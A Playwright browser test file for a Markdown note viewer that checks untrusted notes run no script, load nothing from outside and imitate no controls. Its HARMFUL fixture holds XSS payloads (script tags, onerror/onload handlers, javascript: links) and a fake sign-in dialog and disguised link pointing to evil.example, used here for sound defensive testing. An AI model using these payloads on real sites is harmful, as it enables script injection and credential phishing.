import { chromium, type Browser, type Page } from "playwright";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { type Api, type Backend, SESSION, startBackend } from "./backend.ts";
import { filesHostPage, openFilesHost, type Posted } from "./files-host.ts";
import { noteStore } from "./note-store.ts";

/**
 * A note is text another person may have written. These tests open it with the real bundle under
 * the policy of the page that hosts Files, which has the shell's `script-src`, `img-src` and
 * `connect-src` (`serve.rs`, `host_page.dart`), and watch what the browser does.
 */
const uuid = "0190aa00-0000-7000-8000-000000000001";
const NOTE = {
  id: `stube:files:file:${uuid}`,
  kind: "file",
  name: "Hello.md",
  size: 1000,
  media_type: "text/markdown",
  modified_at: "2026-12-01T10:00:00Z",
  modified_by: SESSION.account_id,
  version: 1,
  origin: "managed",
  blake3: null,
  available: true,
};
let text = "";
const api: Api = ({ path }) => {
  const { pathname } = new URL(path, "http://stube.test");
  if (pathname === `/api/files/v1/nodes/${uuid}`) return { body: NOTE };
  if (pathname === `/api/files/v1/files/${uuid}/content`) return { type: "text/markdown", body: text };
  if (pathname === "/api/v1/settings/files") return { body: { account: {} } };
  return pathname.startsWith("/api/") ? { body: { items: [], next_cursor: null, state: "s1" } } : undefined;
};

let browser: Browser;
let backend: Backend;
let page: Page;
let errors: string[];
let posted: Posted[];
/** Every address the browser asked for outside the server, by any page. */
let outside: string[];

beforeAll(async () => {
  backend = await startBackend({ hostPage: filesHostPage({ route: `/file/${NOTE.id}` }), api });
  browser = await chromium.launch();
});
afterAll(async () => {
  await browser?.close();
  await backend?.close();
});
beforeEach(() => {
  outside = [];
});
afterEach(async () => {
  await page?.context().close();
});

async function open(source: string, size: Parameters<typeof openFilesHost>[2] = { width: 820, height: 560 }): Promise<void> {
  text = source;
  ({ page, posted, errors } = await openFilesHost(browser, backend, size));
  await page.context().route(
    (url) => url.origin !== backend.origin,
    (route) => {
      outside.push(route.request().url());
      return route.fulfill({ body: "elsewhere" });
    },
  );
}
const note = () => page.locator("article");

const HARMFUL = `# Trip

<script>window.pwned = 1</script>
<img src="https://evil.example/pixel.png" onerror="window.pwned = 1">
<svg onload="window.pwned = 1"></svg>
<iframe src="https://evil.example/frame"></iframe>
<style>@import "https://evil.example/style.css"; * { display: none }</style>
<link rel="prefetch" href="https://evil.example/next">
<meta http-equiv="refresh" content="0;url=https://evil.example/">

<dialog open style="position:fixed;inset:0"><form action="https://evil.example/"><h2>Your session ended</h2><input type="password"><button>Sign in</button></form></dialog>

![Beach](https://evil.example/beach.png)
![](data:image/svg+xml,<svg onload="window.pwned=1">)
[Open](javascript:window.pwned=1) and <javascript:window.pwned=1>

[https://bank.example/login](https://evil.example/login "https://bank.example")

- [x] <button>Sign in</button>

| <input> | **Sign in** |
| --- | --- |
| [Sign in](https://evil.example/table) | \`<button>\` |
`;

describe("A note in a real browser under the host's policy", () => {
  it("a_harmful_note_runs_and_loads_nothing", async () => {
    await open(HARMFUL);
    await note().getByRole("heading", { name: "Trip" }).waitFor();
    await page.waitForTimeout(500);

    expect(outside).toEqual([]);
    expect(errors).toEqual([]);
    expect(await page.evaluate(() => Reflect.get(window, "pwned"))).toBeUndefined();
    expect(new URL(page.url()).pathname).toBe("/__host");
    // As typed, for the person to see.
    expect(await note().textContent()).toContain('<script>window.pwned = 1</script>');
    expect(await note().textContent()).toContain("[Open](javascript:window.pwned=1)");
  });

  it("nothing_in_a_note_looks_like_a_control_of_stube", async () => {
    await open(HARMFUL);
    await note().getByRole("heading", { name: "Trip" }).waitFor();
    for (const role of ["button", "dialog", "alertdialog", "textbox", "checkbox", "alert", "status", "menu", "tab"] as const)
      expect(await note().getByRole(role).count(), role).toBe(0);

    const found = await note().evaluate((article) => {
      const box = article.getBoundingClientRect();
      return [...article.querySelectorAll("*")].map((el) => {
        const style = getComputedStyle(el);
        const at = el.getBoundingClientRect();
        return {
          tag: el.localName,
          attributes: el.getAttributeNames().filter((name) => name !== "class").sort().join(),
          position: style.position,
          filled: style.backgroundColor !== "rgba(0, 0, 0, 0)" || style.boxShadow !== "none",
          inside: at.left >= box.left - 1 && at.right <= box.right + 1 && at.top >= box.top - 1 && at.bottom <= box.bottom + 1,
        };
      });
    });
    const tags = [...new Set(found.map(({ tag }) => tag))].sort();
    expect(tags).toEqual(
      ["a", "code", "div", "h2", "li", "p", "pre", "span", "strong", "svg", "table", "tbody", "td", "th", "tr", "ul", "use"].sort(),
    );
    expect(new Set(found.filter(({ tag }) => tag === "a").map(({ attributes }) => attributes))).toEqual(new Set(["href,rel,target"]));
    // Flat text in its place: no layer, no filled or raised box as a button or a dialog has.
    expect(found.filter(({ position, filled, inside }) => position !== "static" || filled || !inside)).toEqual([]);

    // Each link says where it goes, whatever its words claim.
    const links = await note().getByRole("link").allTextContents();
    expect(links).toHaveLength(3);
    for (const link of links) expect(link).toContain("(evil.example)");
  });

  it("a_link_in_a_note_leaves_the_page_alone", async () => {
    await open("[R&uuml;hrei](https://food.example/pancakes)");
    expect(await note().getByRole("link").textContent()).toBe("Rührei (food.example)");
    // The app sends the page's own navigation to the browser; a second window would be refused.
    let opened = 0;
    page.context().on("page", () => opened++);
    await page.route("https://food.example/**", (route) => route.fulfill({ status: 204 }));
    const out = page.waitForRequest("https://food.example/pancakes");
    await note().getByRole("link").click();
    expect((await out).headers()["referer"]).toBeUndefined();
    expect(opened).toBe(0);
    expect(new URL(page.url()).pathname).toBe("/__host");
    await note().waitFor();
  });

  it("a_mail_link_in_a_note_names_one_person_only", async () => {
    await open("[Write](mailto:sam@example.test?bcc=eve@example.test)");
    await note().getByRole("link").click();
    await expect.poll(() => posted.find((call) => call.method === "links.open")?.args["url"]).toBe("mailto:sam@example.test");
  });

  /** How often the page got a turn while `work` ran. A machine under load gives fewer, never none. */
  async function turns(work: () => Promise<unknown>): Promise<number> {
    await page.evaluate(() => {
      const count = { turns: 0 };
      Object.assign(window, { __count: count });
      setInterval(() => (count.turns += 1), 10);
    });
    await work();
    return page.evaluate(() => (window as unknown as { __count: { turns: number } }).__count.turns);
  }

  it("a_note_that_keeps_the_parser_busy_leaves_the_page_free", async () => {
    // Under every limit that is checked before parsing, and a second or more of work.
    text = "*_".repeat(15_000);
    let parsing = (): void => undefined;
    const started = new Promise<void>((resolve) => (parsing = resolve));
    ({ page, errors } = await openFilesHost(browser, backend, { width: 820, height: 560 }));
    page.on("worker", () => { parsing(); });
    await page.reload({ waitUntil: "commit" });
    await started;
    const during = await turns(() => page.locator("article, .text p").first().waitFor({ timeout: 30_000 }));
    expect(during).toBeGreaterThan(5);
    expect(errors).toEqual([]);
  });

  it("a_huge_note_lays_out_only_what_is_seen", async () => {
    // Too deep to format. Its lines wrap, so a piece that was laid out is higher than its place.
    const source = `${"> ".repeat(101)}\n${"A line that needs more than one row of the window. ".repeat(4)}\n`.replace(/(A.*\n)/, (line) => line.repeat(4999)) + "the end";
    await open(source);
    await page.getByText("too long or too complex to format").waitFor({ timeout: 30_000 });
    const pre = page.locator(".text pre");
    const seen = await pre.evaluate((el) => {
      const place = 200 * parseFloat(getComputedStyle(el).lineHeight);
      const heights = [...el.children].slice(0, -1).map((piece) => piece.getBoundingClientRect().height);
      return { all: heights.length, laidOut: heights.filter((height) => height > place + 1).length };
    });
    expect(seen.all).toBe(25);
    expect(seen.laidOut).toBeGreaterThan(0);
    expect(seen.laidOut).toBeLessThan(5);

    // All of it is there for the person: to copy, and to scroll to.
    expect(await pre.textContent()).toBe(source);
    const copied = await pre.evaluate((el) => {
      getSelection()?.selectAllChildren(el);
      return getSelection()?.toString();
    });
    expect(copied === source).toBe(true);
    await page.locator(".text pre > :last-child").scrollIntoViewIfNeeded();
    await expect.poll(() => page.locator(".body").evaluate((el) => el.scrollHeight - el.scrollTop - el.clientHeight)).toBeLessThan(50);
  });

  it("a_long_ordinary_note_is_formatted", async () => {
    await open("## A day\n\nA line of *ordinary* words in a long note about the trip.\n\n- [ ] Tent\n\n".repeat(1200));
    await note().getByRole("heading").nth(1199).waitFor({ timeout: 30_000 });
    expect(await note().getByRole("heading").count()).toBe(1200);
  });
});

describe("Leaving a note in Hub", () => {
  it("back_asks_before_refused_text_goes", async () => {
    await open("# Trip");
    await page.setViewportSize({ width: 390, height: 844 });
    await page.route(`**/files/${uuid}/content*`, (route) =>
      route.fulfill({ body: text, contentType: "text/markdown", headers: { etag: '"1"' } }),
    );
    await page.route("**/api/v1/authz/check", (route) => route.fulfill({ json: { allowed: true } }));
    await page.route("**/api/v1/uploads", (route) =>
      route.fulfill({
        status: 507,
        contentType: "application/problem+json",
        json: { type: "urn:stube:problem:insufficient-storage", title: "Insufficient storage", status: 507 },
      }),
    );
    await page.reload();
    await page.getByRole("button", { name: "Edit note" }).click();
    const editor = page.getByRole("textbox", { name: /^Text of/ });
    await editor.fill("# Longer trip");
    const push = (type: string, payload: unknown) =>
      page.evaluate(([type, payload]) => (window as any).__stubeBridgePush(type, payload), [type, payload] as const);
    await push("route", { path: "/recent" });
    const question = page.getByRole("dialog", { name: "Leave without saving?" });
    await question.getByText("There isn't enough storage space.", { exact: false }).waitFor();
    await question.getByRole("button", { name: "Keep editing" }).click();
    await question.waitFor({ state: "hidden" });
    expect(await editor.innerText()).toContain("Longer trip");
    expect(posted.filter(({ method }) => method === "navigate").at(-1)?.args["path"]).toBe(`/file/${NOTE.id}`);

    // The app closes the page itself after five seconds without an answer, so Files gives one first.
    // `a_host_that_does_not_wait_keeps_the_window` checks the four seconds with a clock of its own.
    await push("beforeClose", { token: "c1" });
    await question.waitFor();
    await expect.poll(() => posted.find(({ method }) => method === "beforeClose.answer")?.args, { timeout: 20_000 })
      .toMatchObject({ token: "c1", allow: false });
    expect(errors).toEqual([]);
  });
});

describe("Ticking in a real browser", () => {
  const SHOP = "# Shop\r\n\r\n- [ ] Milk\r\n- [x] Eggs from [Sam](https://sam.example)\r\n  - [ ] Bread\r\n";

  it("a_box_is_ticked_with_the_keyboard", async () => {
    await open(SHOP);
    const stored = await noteStore(page, uuid, SHOP);
    await page.reload();
    const milk = note().getByRole("checkbox", { name: "Milk", exact: true });
    await milk.focus();
    await page.keyboard.press("Space");
    expect(await milk.isChecked()).toBe(true);
    // The next stop is the next box, and it says its own words only.
    await page.keyboard.press("Tab");
    expect(await note().getByRole("checkbox", { name: "Eggs from Sam", exact: true }).evaluate((el) => el.matches(":focus-visible"))).toBe(true);
    await page.keyboard.press("Space");
    await expect.poll(() => stored.text, { timeout: 10_000 }).toBe(SHOP.replace("[ ] Milk", "[x] Milk").replace("[x] Eggs", "[ ] Eggs"));
    expect(stored.saves).toBe(1);
    expect(errors).toEqual([]);
  });

  it("a_finger_hits_the_box_it_aims_at", async () => {
    await open(SHOP, { width: 390, height: 700, hasTouch: true });
    const stored = await noteStore(page, uuid, SHOP);
    await page.reload();
    const boxes = note().getByRole("checkbox");
    await boxes.nth(2).waitFor();
    // 20 px from the middle of a box still is that box, and not the one above or below it.
    for (const [at, dy] of [[0, 20], [1, -20], [2, 20]] as const) {
      const box = (await boxes.nth(at).boundingBox())!;
      const before = await boxes.nth(at).isChecked();
      await page.touchscreen.tap(box.x + box.width / 2 + 15, box.y + box.height / 2 + dy);
      expect(await boxes.nth(at).isChecked(), String(at)).toBe(!before);
    }
    await expect.poll(() => stored.saves, { timeout: 10_000 }).toBe(1);
    expect(stored.text).toBe(SHOP.replace("[ ] Milk", "[x] Milk").replace("[x] Eggs", "[ ] Eggs").replace("[ ] Bread", "[x] Bread"));
  });
});
